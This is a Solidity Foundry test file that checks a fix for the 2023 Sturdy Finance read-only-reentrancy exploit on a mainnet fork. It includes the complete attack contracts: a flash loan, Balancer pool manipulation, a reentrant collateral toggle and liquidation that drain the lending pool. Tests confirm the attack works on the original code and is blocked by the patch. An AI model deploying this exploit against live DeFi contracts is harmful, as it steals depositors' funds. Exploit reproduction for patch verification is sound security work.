// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Sturdy Finance (June 2023) read-only-reentrancy exploit.
//
// The fix (patch/fix.diff): LendingPool.setUserUseReserveAsCollateral() now starts with
// `_validateOracle(msg.sender)`, the Balancer-Vault reentrancy probe that deposit, withdraw,
// borrow, repay, liquidationCall and finalizeTransfer already ran. Called from inside a
// Balancer exitPool callback, the probe's manageUserBalance() hits the Vault's reentrancy lock
// (BAL#400), so a collateral toggle can no longer be priced with the mid-exit BPT rate.
//
// patch/runtime/<address>.hex is the patched LendingPool source compiled with the on-chain
// implementation's exact settings (libraries linked); it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-06-Sturdy_exp --match-path test/Sturdy_patch.sol -vv

interface IwstETHPatch is IERC20 {
    function unwrap(uint256 _wstETHAmount) external returns (uint256);
}

interface IMetaStablePoolPatch is IERC20 {
    function getPoolId() external view returns (bytes32);
}

interface ISturdyLendingPool {
    function borrow(
        address asset,
        uint256 amount,
        uint256 interestRateMode,
        uint16 referralCode,
        address onBehalfOf
    ) external;

    function getUserAccountData(address user)
        external
        view
        returns (
            uint256 totalCollateralETH,
            uint256 totalDebtETH,
            uint256 availableBorrowsETH,
            uint256 currentLiquidationThreshold,
            uint256 ltv,
            uint256 healthFactor
        );

    function liquidationCall(
        address collateralAsset,
        address debtAsset,
        address user,
        uint256 debtToCover,
        bool receiveAToken
    ) external;

    function setUserUseReserveAsCollateral(address asset, bool useAsCollateral) external;
}

interface ISturdyLPVault {
    function depositCollateralFrom(address _asset, uint256 _amount, address _user) external payable;

    function withdrawCollateral(address _asset, uint256 _amount, uint256 _slippage, address _to) external;
}

interface IBalancerQueriesPatch {
    function queryJoin(
        bytes32 poolId,
        address sender,
        address recipient,
        IBalancerVault.JoinPoolRequest memory request
    ) external returns (uint256 bptOut, uint256[] memory amountsIn);

    function queryExit(
        bytes32 poolId,
        address sender,
        address recipient,
        IBalancerVault.ExitPoolRequest memory request
    ) external returns (uint256 bptIn, uint256[] memory amountsOut);
}

interface ISturdyOraclePatch {
    function getAssetPrice(address asset) external view returns (uint256);
}

WETH9 constant WETH_ = WETH9(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IwstETHPatch constant WSTETH_ = IwstETHPatch(0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0);
IERC20 constant STECRV_ = IERC20(0x06325440D014e39736583c165C2963BA99fAf14E);
IERC20 constant STETH_ = IERC20(0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84);
IMetaStablePoolPatch constant B_STETH_STABLE_ = IMetaStablePoolPatch(0x32296969Ef14EB0c6d29669C550D4a0449130230);
ICurvePool constant LIDO_CURVE_ = ICurvePool(0xDC24316b9AE028F1497c275EB9192a3Ea0f67022);
ISturdyLendingPool constant LENDING_POOL_ = ISturdyLendingPool(0x9f72DC67ceC672bB99e3d02CbEA0a21536a2b657);
ISturdyLPVault constant AURA_BAL_VAULT_ = ISturdyLPVault(0x6AE5Fd07c0Bb2264B1F60b33F65920A2b912151C);
ISturdyLPVault constant CONVEX_CURVE_VAULT_ = ISturdyLPVault(0xa36BE47700C079BD94adC09f35B0FA93A55297bc);
IBalancerVault constant BALANCER_ = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
IAaveFlashloan constant AAVE_V3_ = IAaveFlashloan(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2);
IBalancerQueriesPatch constant BALANCER_QUERIES_ = IBalancerQueriesPatch(0xE39B5e3B6D74016b2F6A9673D7d7493B6DF549d5);
ISturdyOraclePatch constant STURDY_ORACLE_ = ISturdyOraclePatch(0xe5d78eB340627B8D5bcFf63590Ebec1EF9118C89);
address constant CB_STETH_STABLE_ = 0x10aA9eea35A3102Cc47d4d93Bc0BA9aE45557746;
address constant CSTECRV_ = 0x901247D08BEbFD449526Da92941B35D756873Bcd;

/// The flash-loan side of test/Sturdy_exp.sol's ContractTest, moved into its own contract so the
/// same attack can run against both LendingPool versions (Foundry logging removed).
contract SturdyPatchAttacker {
    PatchExploiter public exploiter;

    function run() external {
        address[] memory assets = new address[](2);
        assets[0] = address(WSTETH_);
        assets[1] = address(WETH_);
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = 50_000 * 1e18;
        amounts[1] = 60_000 * 1e18;
        uint256[] memory modes = new uint256[](2);
        AAVE_V3_.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);
    }

    function executeOperation(
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address,
        bytes calldata
    ) external returns (bool) {
        WETH_.withdraw(1100 ether);
        uint256[2] memory amount;
        amount[0] = 1100 ether;
        LIDO_CURVE_.add_liquidity{value: 1100 ether}(amount, 1000 ether);

        exploiter = new PatchExploiter();
        WETH_.transfer(address(exploiter), WETH_.balanceOf(address(this)));
        WSTETH_.transfer(address(exploiter), WSTETH_.balanceOf(address(this)));
        STECRV_.transfer(address(exploiter), STECRV_.balanceOf(address(this)));
        exploiter.yoink();

        LIDO_CURVE_.remove_liquidity_one_coin(STECRV_.balanceOf(address(this)), 0, 1000 * 1e18);
        WSTETH_.unwrap(WSTETH_.balanceOf(address(this)) - amounts[0] - premiums[0]);
        STETH_.approve(address(LIDO_CURVE_), STETH_.balanceOf(address(this)));
        LIDO_CURVE_.exchange(1, 0, STETH_.balanceOf(address(this)), 1);
        WETH_.deposit{value: address(this).balance}();

        IERC20(assets[0]).approve(address(AAVE_V3_), amounts[0] + premiums[0]);
        IERC20(assets[1]).approve(address(AAVE_V3_), amounts[1] + premiums[1]);
        return true;
    }

    receive() external payable {}
}

/// test/Sturdy_exp.sol's Exploiter, unchanged apart from Foundry logging (the in-callback price
/// is stored instead of logged).
contract PatchExploiter {
    address owner;
    uint256 nonce;
    uint256 public priceBefore;
    uint256 public priceInReentrancy;
    uint256 public priceAfter;

    constructor() {
        owner = msg.sender;
    }

    function yoink() external {
        joinBalancerPool();
        depositCollateralAndBorrow();
        exitBalancerPool();
        withdrawCollateralAndLiquidation();
        removeBalancerPoolLiquidity();
        WETH_.deposit{value: address(this).balance}();
        WSTETH_.transfer(owner, WSTETH_.balanceOf(address(this)));
        WETH_.transfer(owner, WETH_.balanceOf(address(this)));
        STECRV_.transfer(owner, STECRV_.balanceOf(address(this)));
    }

    function setJoinData(uint256 amt) internal pure returns (IBalancerVault.JoinPoolRequest memory request) {
        uint256[] memory amountIn = new uint256[](2);
        amountIn[0] = 50_000 * 1e18;
        amountIn[1] = 57_000 * 1e18;
        bytes memory data = abi.encode(uint256(1), amountIn, amt);
        request = IBalancerVault.JoinPoolRequest({
            asset: new address[](2),
            maxAmountsIn: amountIn,
            userData: data,
            fromInternalBalance: false
        });
        request.asset[0] = address(WSTETH_);
        request.asset[1] = address(WETH_);
    }

    function joinBalancerPool() internal {
        bytes32 poolId = B_STETH_STABLE_.getPoolId();
        IBalancerVault.JoinPoolRequest memory request = setJoinData(0);
        (uint256 bptOut,) = BALANCER_QUERIES_.queryJoin(poolId, address(this), address(this), request);
        WSTETH_.approve(address(BALANCER_), 50_000 * 1e18);
        WETH_.approve(address(BALANCER_), 57_000 * 1e18);
        request = setJoinData(bptOut);
        BALANCER_.joinPool(poolId, address(this), address(this), request);
    }

    function depositCollateralAndBorrow() internal {
        STECRV_.approve(address(CONVEX_CURVE_VAULT_), 1000 * 1e18);
        CONVEX_CURVE_VAULT_.depositCollateralFrom(address(STECRV_), 1000 * 1e18, address(this));
        B_STETH_STABLE_.approve(address(AURA_BAL_VAULT_), 233_348_773_557_117_598_739);
        AURA_BAL_VAULT_.depositCollateralFrom(address(B_STETH_STABLE_), 233_348_773_557_117_598_739, address(this));
        LENDING_POOL_.borrow(address(WETH_), 513_367_301_825_658_717_226, 2, 0, address(this));
    }

    function setExitData(uint256 amt) internal pure returns (IBalancerVault.ExitPoolRequest memory request) {
        uint256[] memory amountOut = new uint256[](2);
        bytes memory data = abi.encode(uint256(1), amt);
        request = IBalancerVault.ExitPoolRequest({
            asset: new address[](2),
            minAmountsOut: amountOut,
            userData: data,
            toInternalBalance: false
        });
        request.asset[0] = address(WSTETH_);
        request.asset[1] = address(0);
    }

    function exitBalancerPool() internal {
        bytes32 poolId = B_STETH_STABLE_.getPoolId();
        uint256 amt = B_STETH_STABLE_.balanceOf(address(this));
        IBalancerVault.ExitPoolRequest memory request = setExitData(amt);
        BALANCER_QUERIES_.queryExit(poolId, address(this), address(this), request);
        B_STETH_STABLE_.approve(address(BALANCER_), B_STETH_STABLE_.balanceOf(address(this)));
        priceBefore = STURDY_ORACLE_.getAssetPrice(CB_STETH_STABLE_);
        BALANCER_.exitPool(poolId, address(this), payable(address(this)), request);
    }

    receive() external payable {
        nonce++;
        if (nonce == 1) {
            // Inside Balancer's exitPool payout: the BPT price is read from mid-exit reserves and
            // used to release the steCRV collateral.
            priceInReentrancy = STURDY_ORACLE_.getAssetPrice(CB_STETH_STABLE_);
            LENDING_POOL_.setUserUseReserveAsCollateral(address(CSTECRV_), false);
        }
    }

    function withdrawCollateralAndLiquidation() internal {
        priceAfter = STURDY_ORACLE_.getAssetPrice(CB_STETH_STABLE_);
        CONVEX_CURVE_VAULT_.withdrawCollateral(address(STECRV_), 1000 * 1e18, 10, address(this));
        (, uint256 totalDebt,,,,) = LENDING_POOL_.getUserAccountData(address(this));
        WETH_.approve(address(LENDING_POOL_), totalDebt);
        LENDING_POOL_.liquidationCall(address(B_STETH_STABLE_), address(WETH_), address(this), totalDebt, false);
    }

    function removeBalancerPoolLiquidity() internal {
        bytes32 poolId = B_STETH_STABLE_.getPoolId();
        uint256 amt = B_STETH_STABLE_.balanceOf(address(this));
        IBalancerVault.ExitPoolRequest memory request = setExitData(amt);
        BALANCER_QUERIES_.queryExit(poolId, address(this), address(this), request);
        B_STETH_STABLE_.approve(address(BALANCER_), B_STETH_STABLE_.balanceOf(address(this)));
        BALANCER_.exitPool(poolId, address(this), payable(address(this)), request);
    }
}

contract SturdyPatchTest is Test {
    // Sturdy LendingPool implementation behind the proxy 0x9f72DC67… (the contract the proxy
    // delegatecalls into, and the one the fix changes).
    address constant LENDING_POOL_IMPL = 0x46beA99d977F269399fB3A4637077bB35F075516;
    string constant PATCHED_RUNTIME = "patch/runtime/0x46bea99d977f269399fb3a4637077bb35f075516.hex";
    // The fork state already has code at this test contract's first CREATE address
    // (CreateCollision), so the test deploys its contracts with CREATE2.
    bytes32 constant ATTACKER_SALT = keccak256("sturdy-patch-attacker");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 17_460_609);
        _repairForkCode();
        vm.label(address(LENDING_POOL_), "LendingPool (proxy)");
        vm.label(LENDING_POOL_IMPL, "LendingPool (impl)");
        vm.label(address(BALANCER_), "Balancer Vault");
        vm.label(address(STURDY_ORACLE_), "SturdyOracle");
    }

    /// This folder's anvil_state.json stores every contract's runtime code with 1-21 extra
    /// trailing bytes (each dump = the live eth_getCode bytes + junk). That breaks contracts that
    /// read immutables relative to CODESIZE (the Balancer gauge behind Aura's reward pool), so
    /// test/Sturdy_exp.sol reverts with "call to non-contract address 0x2309ff77…". The EVM
    /// Playground replays this PoC with the live code of all 96 accounts
    /// (scripts/poc-configs/synthetic/Sturdy.codeOverrides.json in crypto.training); this does
    /// the same here by cutting each account's code back to its live length.
    /// Table: 20-byte address + 2-byte live code length, per account.
    bytes constant LIVE_CODE_LENGTHS =
        hex"008aea5036b819b4feaed10b2190fbb3954981e8108c00d1c9e6d7a369f552ca1ed696108410e5ab3b961abb"
        hex"00f54653e66baf7ddcd09f6e59206f8906bfa6ea118206325440d014e39736583c165c2963ba99faf14e0934"
        hex"0a62276bfbf1ad8443f37da8630d407408085c8b23c40a760466e1b4621579a82a39cb56dda2f4e70f031adb"
        hex"0b925ed163218f6662a35e0f0371ac234f9e93710960102633152313c81cd80419b6ecf66d14ad68949a0960"
        hex"1092674c4551cc5418bf896c2313789ee63207800b2210aa9eea35a3102cc47d4d93bc0ba9ae455577460d09"
        hex"15c5620dffac7c7366eed66c20ad222ddbb1ed5729cb17144556fd3424edc8fc8a4c940b2d04936d17eb5b41"
        hex"182b723a58739a9c974cfdb385ceadb237453c283340207893b97246481839d97e9dbfee6672071f16970e0d"
        hex"232a8829570058a693d1d9c4f4f8d52c9691f5ea061726e3a8953769fe1befc784cb1d42ed0b23742e8c07df"
        hex"28a85bff61e6cc98ebb8474957e9ba58fc96dc7a0b222b33cf282f867a7ff693a66e11b0fcc5552e44252efc"
        hex"2f39d218133afab8f2b819b1066c7e434ad94e9e26762f50d538606fa9edd2b11e2446beb18c9d5846bb2eed"
        hex"32296969ef14eb0c6d29669c550d4a04491302305fe437c3ebfd4b0cf66df19a413e92dd21e556915f981201"
        hex"39739943199c0fbfe9e5f1b5b160cd73a64cb85d09603b8ca519122cdd8efb272b0d3085453404b25bd02cbe"
        hex"403c736f7a79e45bee42fd42a6f89a0a46e3801207df40ea6e14800f6040d25a9a5a1e9cc0f5cb6d10661b58"
        hex"46bea99d977f269399fb3a4637077bb35f07551655cc4b50bf720c5754a60dcdeb48be010389cb17f871002d"
        hex"4cfa9ddec7a7c381fc3bd438c5a3cf568a633a3d22cd4d5f47fa6a74757f35c14fd3a6ef8e3c9bc514e80960"
        hex"53799cb6aded2490bf2b15b8f0706e71f05597f107df53f57eaad604307889d87b747fc67ea9de430b010b6b"
        hex"589bb2ab56b725c50fe3a583eee557023ab4f6e607df5a98fcbea516cf06857215779fd812ca3bef1b321d10"
        hex"5bb3b2782341ac5e0a72dad797d0c27dbebfaadc07df5c6d6758c0e3dc6e7ed4c3b678bbf338d5f1d14b0425"
        hex"5f3b5dfeb7b28cdbd7faba78963ee202a494e2a232425f825633039cc42aadc8230e98188f5486a6f8343be5"
        hex"603036fcfa50114770351e65787d98b2c5b78d8824ff613b833aa11092f990d2149902212c32aa7e20563f6f"
        hex"617b89b0e0c87267a2ae3f77fc1b7f83379456da04a267f8df125b796b05895a6dc8ecf944b9556ecb0b1af7"
        hex"6adcd1c2a36efba34801384cc4a18f754a4de20e148c6ae5fd07c0bb2264b1f60b33f65920a2b912151c07df"
        hex"6f5a2ee11e7a772aeb5114a20d0d7c0ff61eb8a0078a716bb759a5f6facdff91f0afb613133d510e15735d45"
        hex"7b8fa4540246554e77fcff140f9114de00f8bb8d0b6b7effd7b47bfd17e52fb7559d3f924201b9dbff3d35d7"
        hex"7f39c581f595b53c5cb19bd0b3f8da6c935e2ca0195c86392dc19c0b719886221c78ab11eb8cf5c528122563"
        hex"87870bca3f3fd6335c3f4ce8392d69350b4fa4e209608a128385580d0becdd30000d8120bf2327c32f2124a1"
        hex"8e72369cc1c38d8bdad868cb05a6db230b469d561d33901247d08bebfd449526da92941b35d756873bcd0d09"
        hex"9518c9063eb0262d791f38d8d6eb0aca33c63ed00e0d96f8165cea3b6cdf17d2d15143ddf741b7f7fae107df"
        hex"9710fd4e5ca524f1049ebed8936c07c81b5eab9f1b5e989aeb4d175e16225e39e87d0d97a3360524ad803455"
        hex"98a60c175ff02fc099383c6f6504a82ad8b85248197099ac10631f69c753ddb595d074422a0922d9056b15d5"
        hex"9ee4530ee122e82c700ef355cc9b8f11079ae63608c39f72dc67cec672bb99e3d02cbea0a21536a2b65707df"
        hex"a36be47700c079bd94adc09f35b0fa93a55297bc07dfa57b8d98dae62b26ec3bcc4a365338157060b2345308"
        hex"ac725cb59d16c81061bdea61041a8a5e73da9ec624bbae7ab96520de3a18e5e111b5eaab095312d7fe84040b"
        hex"af52695e1bb01a16d33d7194c28c42b10e0dbec223ffb1ebf8f77ae002d487e7bde22c6180be0af6a3d407df"
        hex"b5a8f95e3460b5200282941756c06e8120dbc4ab0b22b8ffc3cd6e7cf5a098a1c92f48009765b24088dc0382"
        hex"ba12222222228d8ba445958a75a0704d566bf2c85fc0c02aaa39b223fe8d0a0e5c4f27ead9083c756cc20c34"
        hex"c128468b7ce63ea702c1f104d55a2566b13d3abd2361c128a9954e6c874ea3d62ce62b468ba073093f25270b"
        hex"c2aacf6553d20d1e9d78e365aaba8032af9c85b0134fc96113eed8cab59cd8a66813bcb0ceb29f06d2e40960"
        hex"cb7aecab327d0b2b76db455c132c625b216bace807dfcd137da80193b60de953abf74bad89408a552c471a0c"
        hex"cd4722b7c24c29e0413bdcd9e51404b4539d14ae002dce88686553686da562ce7cea497ce749da109f9f0b40"
        hex"d2fc6478bb694cce27969ec7106c197a454f29af07dfd533a949740bb3306d119cc777fa900ba034cd521111"
        hex"d783c7ff0666bb8245229946d595a819f5b211700491d78ce9cc0893a893aa8c3ea094f73b5be56fe6be07df"
        hex"dc24316b9ae028f1497c275eb9192a3ea0f670223d77ded3f5c67085cb5d4b36ba4d13ab62e1923d34c72b38"
        hex"e1ee5b789ba4ea5287999034fdf293361b53e02407dfe39b5e3b6d74016b2f6a9673d7d7493b6df549d516ef"
        hex"e4683fe8f53da14ca5dac4251eadfb3aa614d5282cf1e5d78eb340627b8d5bcff63590ebec1ef9118c890d4d"
        hex"ea51d7853eefb32b6ee06b1c12e6dcca88be0ffe0960eb6adaadbb20eb19e7b205deca837c13f51b3c6d0d1a"
        hex"ecb456ea5365865ebab8a2661b0c503410e9b3471df5f1cd4193bbc1ad4a23e833170f49d60f3d35a6214509"
        hex"f302f9f50958c5593770fdf4d4812309ff77414f1f3cf403c135812408bfbe8713b5a23a04b3d48aae31383e";

    function _repairForkCode() internal {
        bytes memory t = LIVE_CODE_LENGTHS;
        for (uint256 i; i < t.length; i += 22) {
            address a;
            uint256 n;
            assembly {
                let w := mload(add(add(t, 32), i))
                a := shr(96, w)
                n := and(shr(80, w), 0xffff)
            }
            bytes memory code = a.code;
            require(code.length >= n, "dump shorter than live code");
            assembly {
                mstore(code, n)
            }
            vm.etch(a, code);
        }
    }

    function _applyPatch() internal {
        vm.etch(LENDING_POOL_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// WETH held by Sturdy's aWETH token: the lenders' ETH market.
    function _sturdyWeth() internal view returns (uint256) {
        (bool ok, bytes memory ret) =
            address(LENDING_POOL_).staticcall(abi.encodeWithSignature("getReserveData(address)", address(WETH_)));
        require(ok, "getReserveData");
        address aWeth = abi.decode(_word(ret, 7), (address)); // ReserveData.aTokenAddress
        return WETH_.balanceOf(aWeth);
    }

    function _word(bytes memory data, uint256 i) internal pure returns (bytes memory w) {
        w = new bytes(32);
        for (uint256 j; j < 32; ++j) {
            w[j] = data[i * 32 + j];
        }
    }

    /// Control: on the original LendingPool the attack releases the steCRV collateral inside the
    /// Balancer callback and walks away with ~217.70 WETH of Sturdy's lenders' funds.
    function test_vulnerable_collateralReleasedAndPoolDrained() public {
        uint256 poolBefore = _sturdyWeth();
        SturdyPatchAttacker attacker = new SturdyPatchAttacker{salt: ATTACKER_SALT}();
        attacker.run();
        PatchExploiter ex = attacker.exploiter();
        uint256 profit = WETH_.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: BPT price before exit", ex.priceBefore(), 18);
        emit log_named_decimal_uint("vulnerable: BPT price inside exitPool callback", ex.priceInReentrancy(), 18);
        emit log_named_decimal_uint("vulnerable: BPT price after exit", ex.priceAfter(), 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: Sturdy aWETH lost WETH", poolBefore - _sturdyWeth(), 18);
        assertGt(ex.priceInReentrancy(), ex.priceBefore() * 2, "price is inflated inside the callback");
        assertGt(profit, 200 ether, "attacker profits");
        assertLt(_sturdyWeth() + 200 ether, poolBefore, "Sturdy's WETH market is drained");
    }

    /// The patched LendingPool: the same attack reverts at the collateral toggle inside the Balancer
    /// callback (BAL#400 in the probe; the Vault reports the failed ETH payout as BAL#420), so the
    /// whole flash-loan transaction unwinds and Sturdy keeps its WETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = _sturdyWeth();
        SturdyPatchAttacker attacker = new SturdyPatchAttacker{salt: ATTACKER_SALT}();
        vm.expectRevert(bytes("BAL#420"));
        attacker.run();
        emit log_named_decimal_uint("patched: Sturdy aWETH WETH before", poolBefore, 18);
        emit log_named_decimal_uint("patched: Sturdy aWETH WETH after", _sturdyWeth(), 18);
        assertEq(_sturdyWeth(), poolBefore, "Sturdy keeps its WETH");
        assertEq(WETH_.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// The check itself: for a user whose collateral includes the Balancer BPT,
    /// setUserUseReserveAsCollateral() reverts with BAL#400 when it is entered from inside a
    /// Balancer Vault operation (here a Vault flash loan's callback), and works outside it.
    function test_patched_toggleRevertsInsideVaultContext() public {
        _applyPatch();
        VaultContextToggler t = new VaultContextToggler{salt: ATTACKER_SALT}();
        uint256 steCrv = _mintSteCrv(address(t), 10 ether);
        deal(address(B_STETH_STABLE_), address(t), 10 ether);
        t.depositCollateral(steCrv, 10 ether);
        (uint256 collateral0,,,,,) = LENDING_POOL_.getUserAccountData(address(t));
        t.toggleInsideVault(); // expects BAL#400 inside the callback
        (uint256 collateral1,,,,,) = LENDING_POOL_.getUserAccountData(address(t));
        assertEq(collateral1, collateral0, "nothing changed inside the Vault");
        t.toggle(false); // the same call outside the Vault still works
        (uint256 collateral2,,,,,) = LENDING_POOL_.getUserAccountData(address(t));
        assertLt(collateral2, collateral0, "steCRV no longer counted as collateral");
        emit log_named_decimal_uint("patched: collateral with steCRV (ETH)", collateral0, 18);
        emit log_named_decimal_uint("patched: collateral after toggle outside the Vault (ETH)", collateral2, 18);
    }

    /// The patch keeps the function working for honest users: toggling a collateral off and on
    /// outside any Vault operation succeeds, and the health-factor check still refuses to release
    /// collateral that backs a debt.
    function test_patched_collateralToggleStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 steCrv = _mintSteCrv(alice, 100 ether);

        vm.startPrank(alice);
        STECRV_.approve(address(CONVEX_CURVE_VAULT_), steCrv);
        CONVEX_CURVE_VAULT_.depositCollateralFrom(address(STECRV_), steCrv, alice);
        (uint256 collateral0,,,,,) = LENDING_POOL_.getUserAccountData(alice);
        assertGt(collateral0, 90 ether, "steCRV counted as collateral");

        LENDING_POOL_.setUserUseReserveAsCollateral(CSTECRV_, false);
        (uint256 collateral1,,,,,) = LENDING_POOL_.getUserAccountData(alice);
        assertEq(collateral1, 0, "collateral disabled");

        LENDING_POOL_.setUserUseReserveAsCollateral(CSTECRV_, true);
        (uint256 collateral2,,,,,) = LENDING_POOL_.getUserAccountData(alice);
        assertEq(collateral2, collateral0, "collateral enabled again");

        LENDING_POOL_.borrow(address(WETH_), 50 ether, 2, 0, alice);
        assertEq(WETH_.balanceOf(alice), 50 ether, "borrowed against it");
        vm.expectRevert(bytes("20")); // Errors.VL_DEPOSIT_ALREADY_IN_USE: needed for the debt
        LENDING_POOL_.setUserUseReserveAsCollateral(CSTECRV_, false);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: alice collateral (ETH)", collateral0, 18);
    }

    function _mintSteCrv(address to, uint256 eth) internal returns (uint256 minted) {
        vm.deal(address(this), eth);
        uint256[2] memory amount;
        amount[0] = eth;
        minted = LIDO_CURVE_.add_liquidity{value: eth}(amount, 0);
        STECRV_.transfer(to, minted);
    }
}

/// Holds a small steCRV + BPT collateral position and calls setUserUseReserveAsCollateral() from inside a
/// Balancer Vault flash loan, i.e. while the Vault's reentrancy lock is held.
contract VaultContextToggler is Test {
    function depositCollateral(uint256 steCrv, uint256 bpt) external {
        STECRV_.approve(address(CONVEX_CURVE_VAULT_), steCrv);
        CONVEX_CURVE_VAULT_.depositCollateralFrom(address(STECRV_), steCrv, address(this));
        B_STETH_STABLE_.approve(address(AURA_BAL_VAULT_), bpt);
        AURA_BAL_VAULT_.depositCollateralFrom(address(B_STETH_STABLE_), bpt, address(this));
    }

    function toggle(bool on) external {
        LENDING_POOL_.setUserUseReserveAsCollateral(CSTECRV_, on);
    }

    function toggleInsideVault() external {
        address[] memory tokens = new address[](1);
        tokens[0] = address(WETH_);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 1 ether;
        (bool ok,) = address(BALANCER_).call(
            abi.encodeWithSignature("flashLoan(address,address[],uint256[],bytes)", address(this), tokens, amounts, "")
        );
        require(ok, "vault flash loan");
    }

    function receiveFlashLoan(address[] memory tokens, uint256[] memory amounts, uint256[] memory, bytes memory)
        external
    {
        vm.expectRevert(bytes("BAL#400"));
        LENDING_POOL_.setUserUseReserveAsCollateral(CSTECRV_, false);
        IERC20(tokens[0]).transfer(address(BALANCER_), amounts[0]);
    }
}
